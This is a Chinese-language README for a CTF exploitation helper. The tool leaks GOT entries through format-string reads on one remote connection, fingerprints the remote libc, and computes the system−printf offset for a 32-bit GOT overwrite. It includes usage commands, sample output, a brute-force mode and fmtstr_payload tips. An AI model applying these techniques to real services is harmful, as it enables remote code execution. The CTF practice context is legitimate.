# remote_libc / fingerprint — 远程 libc 指纹

状态：本地离线匹配 PASS；用 DASCTF `axb_2019_fmt32` 的同连接泄漏值得到 `D=-0xe6e0`（与最终 flag 一致）。远程实例之后不稳定，未重复在线跑。

## 做什么

1. 在**同一个远程连接**里用 `%N$s` dump 多个 GOT 符号；
2. 算符号差值；
3. 用本地 libc 候选库 + libc.rip 低 12 位匹配；
4. 输出最可能的 libc、`system`、`/bin/sh`、`D = system - printf`；
5. 可选按 `D` 搜索 `printf@got -> system`（32 位）。

## 用法

> 说明：`fingerprint` 是开发机上 `~/tools/bin/` 的包装器，未包含在本仓库；仓库里直接用 `python3 remote_libc.py`，参数相同。

```bash
# 在线
python3 remote_libc.py ./pwn --host H --port 9999 --ssl --sni H \
  --symbols printf,read,puts,alarm,__libc_start_main,sprintf

# 包装题：实测地址偏移和参数下标
python3 remote_libc.py ./pwn --host H --port 9999 --ssl --sni H \
  --pad 5 --idx 9

# 离线复算（拿到泄漏值后，不再连远程）
python3 remote_libc.py ./pwn --host x --port 1 --no-rip \
  --values "printf=0xf7d85020,read=0xf7e10350,puts=0xf7d9b140,\
alarm=0xf7deb020,__libc_start_main=0xf7d54540,sprintf=0xf7d85080"

# 候选项不够时，按 D 搜索（32 位，慎用）
python3 remote_libc.py ./pwn --host H --port 9999 --ssl --sni H \
  --brute-d -0xf000:-0xd000:0x10
```

## 输出怎么读

```text
[diff] puts +0x16120
[本地候选]
  0.60 (3/5)  ~/tools/libc-candidates/libc6-i386-2.23-0ubuntu11.3.so
    system=0x3a950 binsh=0x15912b D=-0xe6e0
[result] 推荐 D = -0xe6e0（system - printf）
[!] 置信度不足：ratio=0.60 (3/5)，D 仅供参考，写 GOT 前请核对
```

- `ratio` 是差值精确匹配比例；
- `D` 可直接用于 32 位 GOT 写：`target = printf_leak + D`；
- 本地候选比 libc.rip 更可靠时，优先本地候选；但只有 ratio ≥ 0.8、
  或比 rip 高 0.2 以上时才优先本地，否则用 rip 最高的——
  上面这例 ratio 只有 0.60，所以多打了一行 `[!]` 置信度不足警告，
  D 只能当参考，不能直接拿去写 GOT。

## 候选库

```text
~/tools/libc-candidates/
```

当前包含 Ubuntu 16.04 amd64 的 `libc6-i386 2.23-0ubuntu11.3` 的 `/lib32/libc.so.6`。

克隆后 `~/tools/libc-candidates/` 不存在（私有目录，不在仓库内）；工具会跳过它，只扫系统 libc，需要本地候选就用 `--libc-dir <目录>` 指定，可重复。

新增候选：

```bash
# 例：从 deb 提取 32 位 libc
dpkg-deb -x libc6-i386_2.23-0ubuntu11.3_amd64.deb /tmp/x
cp /tmp/x/lib32/libc.so.6 ~/tools/libc-candidates/libc6-i386-2.23-0ubuntu11.3.so
```

也可以临时指定本地 libc 目录（下例是开发机私有题库路径，克隆者换成自己的目录）：

```bash
python3 remote_libc.py ./pwn ... --libc-dir <本地目录>
```

## 重要限制

- 本地 ELF 的 GOT 地址必须和远程二进制一致；远程换编译产物会失效。
- 绝对 base 和写地址不能跨连接；本工具坚持同一连接 dump。
- 低 12 位指纹不受 ASLR 影响，但最终 base 仍要按当前连接重算。
- `sprintf("%s")` 包装题的参数对齐常常是 `4k+1`：
  - `fmtstr_payload` 直接 `offset=8, numbwritten=9` 会失败；
  - 正确写法是 `b"A" + fmtstr_payload(8, ..., numbwritten=10, write_size="byte")`；
  - 或用本仓库的手工逐字节 `%hhn`。
  - `--pad/--idx` 用来实测偏移。
- `--brute-d` 只支持 32 位，且每次尝试一条新连接。
- 指纹匹配到近似 libc 不等于绝对偏移一定正确；以 `uid=`/flag 实测为准。
